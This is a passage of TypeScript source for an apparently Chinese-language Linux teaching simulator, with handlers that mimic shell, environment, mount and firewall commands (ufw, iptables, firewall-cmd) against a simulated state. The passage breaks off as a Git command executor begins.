      return result(state, [err(`umount: ${mountPoint}: not mounted`)], "该挂载点没有挂载设备", "disk", "error");
    }
    const device = state.mounts[mountPoint].device;
    const mpNode = getNode(root, mountPoint, home);
    // 卸载前把挂载点的内容保存到设备上，这样重新挂载数据还在
    if (mpNode?.children) {
      const savedRoot: FsNode = {
        name: device,
        type: "dir",
        children: new Map(mpNode.children),
        owner: "root",
        group: "root",
        mode: 0o755,
        size: 4096,
        modified: new Date(),
      };
      state.devices = { ...(state.devices || {}), [device]: savedRoot };
      mpNode.children = new Map();
    }
    const nextMounts = { ...state.mounts };
    delete nextMounts[mountPoint];
    state.mounts = nextMounts;
    syncMountsFile(state);
    return result(
      state,
      [],
      `卸载了 ${mountPoint}，设备 ${device} 的数据保留在设备里（重新 mount 就会回来）`,
      "disk",
      "umount",
    );
  }

  // ── env / printenv ──
  if (cmd === "env" || cmd === "printenv") {
    const envVars = state.env || DEFAULT_ENV;
    if (cmd === "printenv" && args[0]) {
      const value = envVars[args[0]];
      if (value === undefined) {
        // 真机 printenv 遇到未定义的变量既不打印任何东西，也不报错，只是退出码为 1
        return result(state, [], `printenv ${args[0]}：该变量未定义（真机这里静默退出，退出码 1）`, "terminal", "error");
      }
      return result(state, [{ text: value }], `打印了环境变量 ${args[0]} 的值`, "terminal", "printenv");
    }
    const lines = Object.entries(envVars)
      .sort(([a], [b]) => a.localeCompare(b))
      .map(([k, v]) => `${k}=${v}`);
    return result(state, [{ text: lines.join("\n"), tone: "normal" }], "查看了环境变量", "terminal", cmd === "env" ? "env" : "printenv");
  }

  // ── export ──
  if (cmd === "export") {
    const assign = args.find((a) => /^[A-Za-z_][A-Za-z0-9_]*=/.test(a));
    if (assign) {
      const eq = assign.indexOf("=");
      const key = assign.slice(0, eq);
      const value = assign.slice(eq + 1).replace(/^['"]|['"]$/g, "");
      state.env = { ...(state.env || DEFAULT_ENV), [key]: value };
      syncPwd(state);
      // 真机 export 成功时一个字都不打
      return result(state, [], `导出了环境变量 ${key}=${value}（只对当前会话有效）`, "terminal", "export");
    }
    const envVars = state.env || DEFAULT_ENV;
    const declareLines: ShellLine[] = Object.entries(envVars)
      .sort(([a], [b]) => a.localeCompare(b))
      .map(([k, v]) => ({ text: `declare -x ${k}="${v}"` }));
    return result(state, declareLines, "显示了所有环境变量", "terminal", "export");
  }

  // ── source / . ──
  if (cmd === "source" || cmd === ".") {
    const fileArg = args.find((a) => !a.startsWith("-"));
    if (!fileArg) {
      return result(state, [err(`${cmd}: filename argument required`), { text: `${cmd}: usage: ${cmd} filename [arguments]` }], "缺少文件名", "terminal", "error");
    }
    const resolved = resolvePath(state.cwd, fileArg, home);
    const res = probe(root, resolved, effectiveUser, "read", home);
    if (res.error === "missing") return result(state, [err(`${cmd}: ${fileArg}: No such file or directory`)], "要加载的脚本不存在", "file", "error");
    if (res.error === "denied") return result(state, [linuxError(cmd, fileArg, "denied")], "没有读权限", "permissions", "error");
    if (res.error) return result(state, [linuxError(cmd, fileArg, res.error)], "无法加载该文件", "file", "error");

    // 真的把文件里的赋值语句读进来（支持 NAME=value 和 export NAME=value）
    const env: Record<string, string> = { ...(state.env || DEFAULT_ENV) };
    const applied: string[] = [];
    const skip = new Set(["PWD", "OLDPWD", "HOME", "USER", "LOGNAME", "SHELL"]);
    for (const raw of (res.node!.content || "").split("\n")) {
      const line = raw.trim();
      if (!line || line.startsWith("#")) continue;
      const m = line.match(/^(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)=(.*)$/);
      if (!m) continue;
      const key = m[1];
      if (skip.has(key)) continue;
      const value = expandVars(m[2].replace(/^['"]|['"]$/g, ""), env, home);
      env[key] = value;
      applied.push(`${key}=${value}`);
    }
    state.env = env;
    syncPwd(state);
    // 真机 source 成功时静默，只有脚本里有 echo 才会看到输出
    return result(
      state,
      [],
      `source ${fileArg}：重新加载 shell 环境${applied.length ? `，文件里的变量在当前会话生效（${applied.join("  ")}）` : "（文件里没有需要生效的变量赋值）"}`,
      "terminal",
      "source",
    );
  }

  // ── wc ──
  if (cmd === "wc") {
    const filePath = args.find(a => !a.startsWith("-")) || "";
    if (!filePath) return result(state, [err("wc: missing file operand")], "缺少文件参数", "terminal", "error");
    const resolvedPath = resolvePath(state.cwd, filePath, home);
    const res = probe(root, resolvedPath, effectiveUser, "file", home);
    if (res.error === "missing") return result(state, [linuxError("wc", filePath, "missing")], "文件不存在", "file", "error");
    if (res.error === "denied") return result(state, [linuxError("wc", filePath, "denied")], "没有读权限", "permissions", "error");
    if (res.error === "notfile") return result(state, [linuxError("wc", filePath, "notfile")], "是目录不是文件", "file", "error");
    const content = res.node!.content || "";
    const counts: Record<string, number> = {
      l: fileLines(content).length,          // 行
      w: content.split(/\s+/).filter(Boolean).length,  // 词
      c: byteLength(content),                // 字节（不是字符）
    };
    // -l / -w / -c 能单独用，也能写成 -lw 一起要；真机的计数顺序固定是 行 词 字节
    const asked = args.filter(a => /^-[a-zA-Z]+$/.test(a)).flatMap(a => a.slice(1).split(""));
    const picked = ["l", "w", "c"].filter(f => asked.includes(f));
    const keys = picked.length ? picked : ["l", "w", "c"];
    const values = keys.map(k => counts[k]);
    const label = keys.map(k => (k === "l" ? "行数" : k === "w" ? "词数" : "字节数")).join("、");
    if (values.length === 1) {
      return result(state, [{ text: `${values[0]} ${filePath}` }], `统计了 ${filePath} 的${label}`, "file", "wc");
    }
    // 一次要多个数时真机把它们按同一宽度对齐
    const width = Math.max(...values.map(v => String(v).length));
    return result(state, [{ text: `${values.map(v => String(v).padStart(width)).join(" ")} ${filePath}` }], `统计了 ${filePath} 的${label}`, "file", "wc");
  }

  // ── sort / uniq / cut ──
  // 单用时输入来自文件参数，和管道里那一段完全是同一套逻辑，所以直接复用
  if (cmd === "sort" || cmd === "uniq" || cmd === "cut") {
    const stage = pipeStage(actual, null, { root, state, effectiveUser, home });
    if ("error" in stage) return result(state, [stage.error], "缺少输入", "terminal", "error");
    return result(state, stage.lines.map(text => ({ text })), `对输入做了 ${cmd} 处理`, "file", stage.action);
  }

  // ── history ──
  if (cmd === "history") {
    return result(state, HISTORY_LINES.map(text => ({ text })), "查看了命令历史", "terminal", "history");
  }

  // ── clear ──
  if (cmd === "clear") {
    return result(state, [], "清屏", "terminal", "clear");
  }

  // ── reboot/poweroff/shutdown ──
  if (cmd === "reboot" || cmd === "poweroff" || cmd === "shutdown") {
    if (!isRoot) return result(state, [rootRequired(cmd, cmd)], "需要管理员权限（root 或 sudo）", "permissions", "error");
    return result(state, [{ text: `(teaching simulation: ${cmd} is not actually executed, the machine stays up)`, tone: "warn" }], `模拟执行了 ${cmd}`, "system", "system");
  }

  // ── System info commands ──
  if (cmd === "uname") {
    if (hasFlag("-a")) return result(state, [{ text: "Linux ops-lab 5.15.0-generic x86_64 GNU/Linux #62-Ubuntu SMP" }], "查看了完整的内核和系统信息", "system", "uname");
    return result(state, [{ text: "Linux" }], "查看了内核名称", "system", "uname");
  }
  if (cmd === "hostnamectl") return result(state, [{ text: "Static hostname: ops-lab\nOperating System: Ubuntu 22.04 LTS\nKernel: Linux 5.15.0\nArchitecture: x86-64" }], "查看了主机名和系统详情", "system", "hostnamectl");
  if (cmd === "lscpu") return result(state, [{ text: "Architecture:        x86_64\nCPU(s):              4\nModel name:          Intel(R) Xeon(R) E5-2686 v4 @ 2.30GHz\nCPU MHz:             2300.068\nL3 Cache:            46080K\nCore(s) per socket:  4" }], "查看了 CPU 信息", "system", "lscpu");

  // lsblk 跟着挂载表变：卸载了 /mnt/usb，这里就不该再显示挂载点
  if (cmd === "lsblk") {
    const mounts = state.mounts || DEFAULT_MOUNTS;
    const mpOf = (dev: string) => Object.keys(mounts).find((mp) => mounts[mp].device === dev) || "";
    const rows = [
      "NAME   MAJ:MIN RM  SIZE RO TYPE MOUNTPOINT",
      `sda      8:0    0   50G  0 disk `,
      `├─sda1   8:1    0   50G  0 part ${mpOf("/dev/sda1")}`,
      `├─sda2   8:2    0  450G  0 part ${mpOf("/dev/sda2")}`,
      `sdb      8:16   0  100G  0 disk `,
      `└─sdb1   8:17   0  100G  0 part ${mpOf("/dev/sdb1")}`,
      `sdc      8:32   1   16G  0 disk `,
      `└─sdc1   8:33   1   16G  0 part ${mpOf("/dev/sdc1")}`,
      `sdd      8:48   0  200G  0 disk `,
      `└─sdd1   8:49   0  200G  0 part ${mpOf("/dev/sdd1")}`,
      `sde      8:64   0  500G  0 disk `,
      `└─sde1   8:65   0  500G  0 part ${mpOf("/dev/sde1")}`,
    ];
    return result(state, [{ text: rows.join("\n") }], "查看了块设备和分区（跟随当前挂载表）", "disk", "lsblk");
  }

  // blkid：设备的 UUID 和文件系统类型
  if (cmd === "blkid") {
    const rows = Object.entries(DEVICE_META).map(([dev, m], i) => {
      const label = dev === "/dev/sdc1" ? " LABEL=\"USB-DISK\"" : dev === "/dev/sdb1" ? " LABEL=\"DATA\"" : "";
      return `${dev}: UUID="5f2a${i}ba9-${i}c3d-4e${i}f-9a${i}b-${i}8d7e6f5a4b3${i}"${label} TYPE="${m.fs}"`;
    });
    return result(state, [{ text: rows.join("\n") }], "查看了各设备的 UUID 和文件系统类型", "disk", "blkid");
  }

  if (cmd === "free") {
    const rows = hasFlag("-h")
      ? "               total        used        free      shared  buff/cache   available\nMem:           7.6Gi       2.9Gi       2.1Gi       120Mi       2.6Gi       4.4Gi\nSwap:          2.0Gi          0B       2.0Gi"
      : "              total        used        free      shared  buff/cache   available\nMem:        7976480     3045200     2152740      122880     2778540     4635060\nSwap:       2097148           0     2097148";
    return result(state, [{ text: rows }], `查看了内存使用情况${hasFlag("-h") ? "（人类可读单位）" : ""}`, "system", "free");
  }
  if (cmd === "uptime") return result(state, [{ text: ` 10:24:01 up 34 days,  2:15,  1 user,  load average: 0.15, 0.25, 0.30` }], "查看了系统运行时间和负载", "system", "uptime");
  if (cmd === "ip" || cmd === "ifconfig") {
    if (args[0] === "route" || args[0] === "r") {
      return result(state, [{ text: "default via 192.168.1.1 dev eth0 proto dhcp metric 100\n192.168.1.0/24 dev eth0 proto kernel scope link src 192.168.1.100" }], "查看了路由表（默认网关）", "network", "ip-route");
    }
    if (args[0] === "addr" || args[0] === "a" || cmd === "ifconfig") {
      return result(state, [{ text: "1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536\n    inet 127.0.0.1/8 scope host lo\n2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500\n    inet 192.168.1.100/24 brd 192.168.1.255 scope global eth0\n    ether 02:42:ac:11:00:02" }], "查看了网络接口和 IP 地址", "network", "ip");
    }
    return result(state, [{ text: "Usage: ip [ OPTIONS ] OBJECT { COMMAND | help }\n       ip addr   - show addresses\n       ip route  - show the routing table" }], "提示了 ip 的用法", "network", "ip");
  }
  if (cmd === "ss" || cmd === "netstat") {
    const listening = hasFlag("-l") || hasFlag("-tulnp");
    return result(state, [{
      text: renderSs(state),
    }, { text: listening ? "State: LISTEN only (use ss -a for all sockets)" : "All sockets", tone: "info" }], "查看了监听端口", "network", listening ? "ss-listen" : "ss");
  }
  // ── 防火墙：ufw（Ubuntu 上的日常门面） ──
  if (cmd === "ufw") {
    // 真机上 ufw 是个 shell 脚本，第一句就检查 euid —— 连 ufw status 都要 root
    if (!isRoot) {
      return result(state, [err("ERROR: You need to be root to run this script")], "需要管理员权限（root 或 sudo）", "permissions", "error");
    }
    if (args.includes("--version")) {
      return result(state, [{ text: "ufw 0.36.1\nCopyright 2008-2021 Canonical Ltd." }], "查看了 ufw 版本", "firewall", "ufw-version");
    }
    const sub = (args.find((a) => !a.startsWith("-")) || "status").toLowerCase();
    const tail = args.slice(args.indexOf(sub) + 1);
    const table = fw(state);

    if (sub === "status") {
      const verbose = tail.includes("verbose");
      const numbered = tail.includes("numbered");
      return result(
        state,
        [{ text: renderUfwStatus(state, { verbose, numbered }).join("\n") }],
        `查看了 ufw 状态${verbose ? "（含默认策略）" : numbered ? "（带行号）" : ""}`,
        "firewall",
        "ufw-status",
      );
    }
    if (sub === "enable") {
      table.enabled = true;
      // 内核表是按 /etc/ufw 里的配置重建的：之前写下的规则这会儿才真正进内核
      for (const r of table.rules) if (r.origin === "ufw" && r.permanent) r.runtime = true;
      return result(state, [ok("Firewall is active and enabled on system startup")], "启用了 ufw 防火墙", "firewall", "ufw-enable");
    }
    if (sub === "disable") {
      table.enabled = false;
      // 关掉 = 内核里 ufw 那部分规则全撤掉（配置文件还在，再 enable 就回来）
      for (const r of table.rules) if (r.origin === "ufw") r.runtime = false;
      return result(state, [ok("Firewall stopped and disabled on system startup")], "关闭了 ufw 防火墙", "firewall", "ufw-disable");
    }
    if (sub === "reload") {
      // reload 会把永久配置重新灌进内核 —— 手工在 iptables 里删掉的 ufw 规则会因此「复活」
      for (const r of table.rules) if (r.origin === "ufw" && r.permanent) r.runtime = true;
      return result(state, [ok("Firewall reloaded")], "重载了 ufw 规则", "firewall", "ufw-reload");
    }
    if (sub === "default") {
      const policyText = (tail[0] || "").toLowerCase();
      const direction = (tail[1] || "incoming").toLowerCase();
      if ((policyText !== "allow" && policyText !== "deny") || (direction !== "incoming" && direction !== "outgoing")) {
        return result(state, [err("ERROR: Wrong number of arguments")], "命令未识别", "terminal", "error");
      }
      if (direction === "incoming") table.defaultIncoming = policyText;
      else table.defaultOutgoing = policyText;
      return result(state, [
        ok(`Default ${direction} policy changed to '${policyText}'`),
        { text: "(be sure to update your rules accordingly)" },
      ], `把默认${direction === "incoming" ? "入站" : "出站"}策略设成了 ${policyText}`, "firewall", "ufw-default");
    }
    if (["allow", "deny", "reject", "limit", "insert", "delete"].includes(sub)) {
      // reject / limit 在真机上分别是「回拒包」和「限速放行」，这里都按拒绝 / 放行处理；
      // delete 的动作词在尾巴上（ufw delete deny 3306/tcp），要单独取一次
      const toks = tail.filter(Boolean);
      const verb = sub === "delete" ? (toks[0] || "").toLowerCase() : sub;
      const action: FirewallRule["action"] = verb === "deny" || verb === "reject" ? "DENY" : "ALLOW";
      let from = "Anywhere";
      let portSpec: string | null = null;
      let protoForce: "tcp" | "udp" | "any" | null = null;
      let badSource = false;
      for (let i = 0; i < toks.length; i += 1) {
        const t = toks[i].toLowerCase();
        if ((t === "from" || t === "to") && toks[i + 1]) {
          // 「to any port 22」里的 to 是目的地址，只有 from 后面跟的才是来源
          if (t === "from") {
            const parsed = normalizeFrom(toks[i + 1]);
            if (parsed == null) badSource = true;
            else from = parsed;
          }
          i += 1;
          continue;
        }
        if ((t === "port" || t === "proto") && toks[i + 1]) {
          const val = toks[i + 1].toLowerCase();
          if (t === "proto") protoForce = val === "tcp" || val === "udp" ? val : "any";
          else portSpec = val;
          i += 1;
          continue;
        }
        if (["any", "in", "on", "out", "log", "log-all", "comment", "app"].includes(t)) continue;
        if (t.startsWith("-")) continue;
        if (!portSpec && parsePortSpec(t)) portSpec = t;
      }
      if (badSource) return result(state, [err("ERROR: Bad source address")], "来源地址写错了", "terminal", "error");
      const spec = portSpec ? parsePortSpec(portSpec) : null;
      if (!spec && from === "Anywhere") {
        return result(state, [err("ERROR: Wrong number of arguments")], "命令未识别", "terminal", "error");
      }
      const proto = protoForce && protoForce !== "any" ? protoForce : spec?.proto ?? "any";
      if (sub === "delete") {
        const removed = fwDeleteRule(state, { origin: "ufw", action, port: spec?.port || undefined, proto, from: from !== "Anywhere" ? from : undefined });
        if (!removed) {
          return result(state, [
            err("ERROR: Could not delete non-existent rule"),
            err("ERROR: Could not delete non-existent rule (v6)"),
          ], "要删的规则不存在", "terminal", "error");
        }
        return result(state, [ok("Rules updated"), ok("Rules updated (v6)")], "删掉了一条 ufw 规则", "firewall", "ufw-delete");
      }
      const rule: FirewallRule = {
        port: spec?.port || "",
        proto,
        action,
        from,
        origin: "ufw",
        // 防火墙没开的时候写的规则只是进了 /etc/ufw，enable 之后才真正生效
        runtime: table.enabled,
        permanent: true,
      };
      fwAddRule(state, rule);
      return result(
        state,
        [ok("Rules updated"), ok("Rules updated (v6)")],
        `${action === "ALLOW" ? "放行" : "拒绝"}了 ${rule.port ? portDisplay(rule.port, rule.proto) : rule.from}`,
        "firewall",
        "ufw-rule",
      );
    }
    return result(state, [err("ERROR: Invalid syntax")], "命令未识别", "terminal", "error");
  }

  // ── 防火墙：iptables（内核表的原始接口，ufw 底下用的就是它） ──
  if (cmd === "iptables" || cmd === "iptables-legacy") {
    if (!isRoot) {
      return result(state, [
        err("iptables v1.8.7 (legacy): can't initialize iptables table 'filter': Permission denied (you must be root)"),
        { text: "Perhaps iptables or your kernel needs to be upgraded." },
      ], "需要管理员权限（root 或 sudo）", "permissions", "error");
    }
    const shortLetters = args.filter((a) => /^-[^-]/.test(a)).join("");
    const longFlags = args.filter((a) => a.startsWith("--"));
    const hasShort = (c: string) => shortLetters.includes(c);
    const hasLong = (f: string) => longFlags.includes(f);
    const table = fw(state);
    const chainArg = args.find((a) => /^(INPUT|OUTPUT|FORWARD)$/.test(a)) || "INPUT";

    if (hasShort("L") || hasLong("--list")) {
      const numeric = hasShort("n") || hasLong("--numeric");
      const lineNumbers = hasLong("--line-numbers") || hasLong("--numbers");
      return result(
        state,
        [{ text: renderIptables(state, { numeric, lineNumbers, chain: chainArg }).join("\n") }],
        `查看了 ${chainArg} 链的规则${numeric ? "（数字格式）" : ""}${lineNumbers ? "（带行号）" : ""}`,
        "firewall",
        "iptables-list",
      );
    }
    if (hasShort("S")) {
      const lines = [
        `-P INPUT ${iptablesPolicy(state, "INPUT")}`,
        "-P FORWARD ACCEPT",
        `-P OUTPUT ${iptablesPolicy(state, "OUTPUT")}`,
        ...iptablesSpecLines(state),
      ];
      return result(state, [{ text: lines.join("\n") }], "按规则语法的格式打印了整张 filter 表", "firewall", "iptables-s");
    }
    if (hasShort("A") || hasShort("I") || hasLong("--append") || hasLong("--insert")) {
      const parsed = parseIptablesSpec(args);
      if (!parsed.action) {
        return result(state, [err("iptables: No chain/target/match by that name.")], "规则没写全（缺 -j ACCEPT/DROP）", "terminal", "error");
      }
      fwAddRule(state, {
        port: parsed.port,
        proto: parsed.proto,
        action: parsed.action,
        from: parsed.from,
        origin: "iptables",
        runtime: true,
        // 手工加的规则只在内存里，reboot 就没了 —— 要 iptables-save 存成文件才算落盘
        permanent: false,
      });
      // 真机 iptables -A 成功时一个字都不打
      return result(state, [], `在 ${parsed.chain} 链上加了一条 ${parsed.action === "ALLOW" ? "ACCEPT" : "DROP"} 规则`, "firewall", "iptables-append");
    }
    if (hasShort("D") || hasLong("--delete")) {
      const parsed = parseIptablesSpec(args);
      // 写法一：按 --line-numbers 里看到的行号删（应急时最常用）
      if (parsed.bareNumber != null) {
        const rows = liveRules(state);
        const target = rows[parsed.bareNumber - 1];
        if (!target) {
          return result(state, [err("iptables: Index of deletion too big.")], "行号超出范围", "terminal", "error");
        }
        table.rules.splice(table.rules.indexOf(target), 1);
        return result(state, [], `按行号删掉了 ${parsed.chain} 链第 ${parsed.bareNumber} 条规则`, "firewall", "iptables-delete");
      }
      // 写法二：把规则原样再写一遍
      const removed = parsed.action
        ? fwDeleteRule(state, { action: parsed.action, port: parsed.port || undefined, proto: parsed.proto, from: parsed.port ? undefined : parsed.from, runtimeOnly: true })
        : false;
      if (!removed) {
        return result(state, [err("iptables: Bad rule (does a matching rule exist in that chain?).")], "没找到要删的规则", "terminal", "error");
      }
      return result(state, [], "删掉了一条匹配的规则", "firewall", "iptables-delete");
    }
    if (hasShort("F") || hasLong("--flush")) {
      // -F 清空的是内核里的表：写在配置文件里的规则（ufw / firewalld）reload 一下就回来，
      // 手工 -A 加的规则没进任何配置文件，这才是真没了
      const keep = table.rules.filter((r) => r.permanent);
      for (const r of keep) r.runtime = false;
      table.rules = keep;
      return result(state, [], "清空了 filter 表里的规则", "firewall", "iptables-flush");
    }
    if (hasShort("P") || hasLong("--policy")) {
      const idx = args.findIndex((a) => a === "-P" || a === "--policy");
      const chain = args[idx + 1] || "INPUT";
      const policy = (args[idx + 2] || "").toLowerCase();
      if (policy !== "drop" && policy !== "accept") {
        return result(state, [err("iptables: Bad policy name. Run 'dmesg' for more information.")], "策略名写错了", "terminal", "error");
      }
      if (chain === "INPUT") table.defaultIncoming = policy === "drop" ? "deny" : "allow";
      else if (chain === "OUTPUT") table.defaultOutgoing = policy === "drop" ? "deny" : "allow";
      return result(state, [], `把 ${chain} 链的默认策略设成了 ${policy.toUpperCase()}`, "firewall", "iptables-policy");
    }
    return result(state, [
      { text: "iptables v1.8.7 (legacy)" },
      err("Try `iptables -h' or 'iptables --help' for more information."),
    ], "提示了 iptables 的用法", "firewall", "iptables-usage");
  }

  // ── iptables-save：把内核里正在生效的表导出来（重定向存文件才算持久化） ──
  if (cmd === "iptables-save") {
    if (!isRoot) {
      return result(state, [err("iptables-save: Permission denied (you must be root)")], "需要管理员权限（root 或 sudo）", "permissions", "error");
    }
    return result(state, [{ text: iptablesSaveLines(state).join("\n") }], "导出了当前生效的整张 filter 表", "firewall", "iptables-save");
  }

  // ── 防火墙：firewall-cmd（CentOS / RHEL 那一套，运行时区 + 永久区两本账） ──
  if (cmd === "firewall-cmd") {
    const longFlags = args.filter((a) => a.startsWith("--"));
    const has = (f: string) => longFlags.includes(f) || longFlags.some((x) => x.startsWith(`${f}=`));
    const valueOf = (f: string): string | null => {
      const inline = args.find((a) => a.startsWith(`${f}=`));
      if (inline) return inline.slice(f.length + 1);
      const idx = args.indexOf(f);
      return idx >= 0 ? args[idx + 1] ?? null : null;
    };
    const table = fw(state);
    if (has("--version")) return result(state, [{ text: "firewall-cmd 0.9.3" }], "查看了 firewalld 版本", "firewall", "firewalld-version");
    if (has("--state")) {
      return result(state, [{ text: table.enabled ? "running" : "not running" }], `查看了 firewalld 状态（${table.enabled ? "运行中" : "未运行"}）`, "firewall", "firewalld-state");
    }
    if (!table.enabled) {
      return result(state, [err("FirewallD is not running")], "firewalld 没在运行", "terminal", "error");
    }
    const permanent = has("--permanent");
    if (has("--list-all") || has("--list-all-zones")) {
      if (permanent) {
        return result(state, [{
          text: [
            "public (permanent)",
            "  target: default",
            `  services: ${firewalldServices(state, true).join(" ")}`,
            `  ports: ${firewalldPorts(state, true).join(" ")}`,
          ].join("\n"),
        }], "查看了永久配置里的 public 区", "firewall", "firewalld-list");
      }
      return result(state, [{ text: renderFirewalldZone(state).join("\n") }], "查看了 public 区的运行时规则", "firewall", "firewalld-list");
    }
    if (has("--list-ports")) return result(state, [{ text: firewalldPorts(state, permanent).join(" ") }], "列出了已放行的端口", "firewall", "firewalld-list");
    if (has("--list-services")) return result(state, [{ text: firewalldServices(state, permanent).join(" ") }], "列出了已放行的服务", "firewall", "firewalld-list");
    if (has("--get-default-zone") || has("--get-active-zones")) return result(state, [{ text: "public" }], "查看了默认区域", "firewall", "firewalld-zone");

    const mutating = has("--add-port") || has("--remove-port") || has("--add-service") || has("--remove-service") || has("--reload") || has("--runtime-to-permanent");
    if (mutating && !isRoot) {
      // 真机上 firewalld 走 polkit 授权，非 root 就是这个两行报错
      return result(state, [
        err("Authorization failed."),
        err("Make sure polkit agent is running or run the application as superuser."),
      ], "需要管理员权限（root 或 sudo）", "permissions", "error");
    }
    if (has("--reload")) {
      firewalldReload(state);
      return result(state, [ok("success")], "重载了 firewalld（运行时区按永久配置重建）", "firewall", "firewalld-reload");
    }
    if (has("--runtime-to-permanent")) {
      for (const r of table.rules) if (r.origin === "firewalld") r.permanent = true;
      return result(state, [ok("success")], "把运行时区的规则写进了永久配置", "firewall", "firewalld-persist");
    }
    const addPort = valueOf("--add-port");
    const removePort = valueOf("--remove-port");
    const addService = valueOf("--add-service");
    const removeService = valueOf("--remove-service");
    if (addPort || removePort || addService || removeService) {
      const specText = (addPort || removePort || addService || removeService || "").toLowerCase();
      const spec = parsePortSpec(specText);
      if (!spec) {
        return result(state, [
          { text: "usage: see firewall-cmd man page" },
          err(`firewall-cmd: error: invalid port: ${specText}`),
        ], "端口 / 服务名写错了", "terminal", "error");
      }
      if (removePort || removeService) {
        const removed = fwDeleteRule(state, { origin: "firewalld", action: "ALLOW", port: spec.port, proto: spec.proto });
        if (!removed) {
          return result(state, [err(`Warning: NOT_ENABLED: ${spec.port}:${spec.proto === "any" ? "tcp" : spec.proto}`)], "要移除的规则本来就不存在", "terminal", "error");
        }
        return result(state, [ok("success")], `移除了 ${portDisplay(spec.port, spec.proto)}`, "firewall", "firewalld-rule");
      }
      fwAddRule(state, {
        port: spec.port,
        proto: spec.proto === "any" ? "tcp" : spec.proto,
        action: "ALLOW",
        from: "Anywhere",
        origin: "firewalld",
        // --permanent 只写配置文件，要再 --reload 才进运行时区（这就是那个经典坑）
        runtime: !permanent,
        permanent,
        service: addService ? specText : undefined,
      });
      return result(
        state,
        [ok("success")],
        `${permanent ? "永久配置里" : "运行时区"}加了 ${addService ? specText : portDisplay(spec.port, spec.proto)}`,
        "firewall",
        "firewalld-rule",
      );
    }
    return result(state, [
      { text: "usage: see firewall-cmd man page" },
      err("firewall-cmd: error: no such option"),
    ], "命令未识别", "terminal", "error");
  }

  if (cmd === "fdisk") {
    const rows = Object.entries(DEVICE_META).filter(([d]) => /(1|2)$/.test(d)).flatMap(([dev, m]) => [
      `Disk ${dev}: ${m.size}, 0 bytes, 104857600 sectors`,
      `Device     Boot  Start      End  Sectors  Size Id Type`,
      `${dev}  *      2048  ${m.size === "450G" ? "943718399" : "104857599"}  ${m.size === "450G" ? "941373952" : "104855552"}  ${m.size} 83 Linux`,
      "",
    ]);
    return result(state, [{ text: rows.join("\n") }], "查看了磁盘分区详情", "disk", "fdisk");
  }
  if (cmd === "dmesg") return result(state, [{ text: "[    0.000000] Linux version 5.15.0-generic\n[    0.872123] eth0: link up\n[ 1823.456789] EXT4-fs (sdb1): mounted filesystem" }], "查看了内核启动日志", "system", "dmesg");
  if (cmd === "sysctl") return result(state, [{ text: "kernel.hostname = ops-lab\nnet.ipv4.ip_forward = 1\nvm.swappiness = 60" }], "查看了内核参数", "system", "sysctl");
  if (cmd === "ulimit") {
    return result(state, [{ text: "core file size          (blocks, -c) 0\ndata seg size           (kbytes, -d) unlimited\nscheduling priority             (-e) 0\nfile size               (blocks, -f) unlimited\npending signals                 (-i) 31337\nmax locked memory       (kbytes, -l) 65536\nopen files                      (-n) 1024\npipe size            (512 bytes, -p) 8\nstack size              (kbytes, -s) 8192\ncpu time               (seconds, -t) unlimited\nmax user processes              (-u) 31337\nvirtual memory          (kbytes, -v) unlimited" }], "查看了当前用户的各种资源上限", "system", "ulimit");
  }

  // ── help ──
  // 部署平台的这台机器上跑的是「把应用发出去」那一套工具，和纯运维机不一样，
  // 所以 help 得说自己这台机器认识的命令（linux 那份照旧，一字不改）
  if (cmd === "help" && state.platform === "deploy") {
    return result(state, [
      { text: "These are the deployment commands this lab understands:" },
      { text: "" },
      { text: "  basics    pwd whoami id ls cd cat head tail grep find cp mv mkdir touch rm echo chmod chown ln" },
      { text: "  editors   vim vi  (i insert · Esc · :wq save · :%s|old|new| replace)" },
      { text: "  pager     less more  (inside: space next page · b back · j/k line · g/G first/last · /pattern · n next · q quit)" },
      { text: "  build     mvn clean package  npm ci  npm run build  pnpm install  pnpm build  go build -o  java -jar" },
      { text: "  python    python3 -m venv  pip install -r  uvicorn  (.venv/bin/pip works too)" },
      { text: "  process   ps top kill pkill  (kill takes the PID that ss -lntp shows)" },
      { text: "  services  systemctl start stop restart reload daemon-reload enable status is-enabled" },
      { text: "  logs      journalctl -u <unit> -n 50  (a failing unit explains itself here)" },
      { text: "  nginx     nginx -t test the config · nginx -s reload · nginx -T dump it · systemctl reload nginx" },
      { text: "  network   ss -lntp  curl  curl -I  curl -s  (curl against port 80 goes through nginx)" },
      { text: "  runtime   pm2 start list logs save  ·  docker build -t  docker run -d -p  docker ps  docker logs" },
      { text: "  files     tar unzip  (unzip a release bundle before copying it into /var/www)" },
      { text: "  users     sudo su exit" },
      { text: "  misc      which env export history clear" },
      { text: "  pipes |  redirect >  append >> are supported as well" },
    ], "查看了支持的命令", "terminal", "help");
  }

  if (cmd === "help") {
    return result(state, [
      { text: "These are the Linux commands this lab understands:" },
      { text: "" },
      { text: "  basics    pwd whoami id hostname ls cd cat head tail cp mv mkdir touch rm echo" },
      { text: "  search    grep find" },
      { text: "  perms     chmod chown ln" },
      { text: "  editors   vim vi" },
      { text: "  pager     less more  (inside: space next page · b back · j/k line · g/G first/last · /pattern · n next · h help · q quit)" },
      { text: "  archives  tar" },
      // 短参数是长在命令后面的，单看命令名看不出来 —— 这里点一下每个字母在各自命令里的意思
      { text: "  flags     ls -a -l -h · tar -c -x -t -z -v -f -C · grep -c -l -v -w -i · wc -l -w -c · head/tail -n -c -f · rm -f -r · cp/mv -v" },
      { text: "  process   ps top" },
      { text: "  system    du df free uptime uname hostnamectl lscpu lsblk blkid ip ss fdisk dmesg sysctl ulimit" },
      { text: "  services  systemctl crontab" },
      { text: "  firewall  ufw iptables iptables-save firewall-cmd" },
      { text: "  users     sudo su exit" },
      { text: "  mounts    mount umount (root or sudo required)" },
      { text: "  env       env printenv export source ." },
      { text: "  misc      wc sort history clear" },
      { text: "  pipes |  redirect >  append >> are supported as well" },
    ], "查看了支持的命令", "terminal", "help");
  }

  // ── Fallback ──
  // 真机 bash 只回一句 command not found，不会有任何中文安慰话
  return result(state, [err(`bash: ${cmd}: command not found`)], "命令未识别", "terminal", "error");
}

// ─── Git Executor ────────────────────────────────────────────

function executeGit(command: string, state: ShellState): CommandResult {
  if (command === "git init") { state.remote = null; return result(state, [ok("Initialized empty Git repository in ~/project/.git/")], "创建了 .git：项目开始拥有版本历史", "local", "git-init"); }
  if (command === "git status") {
    // 冲突期间 status 说的是另一番话：unmerged paths / still merging
    if (state.conflict && !state.conflict.resolved) {
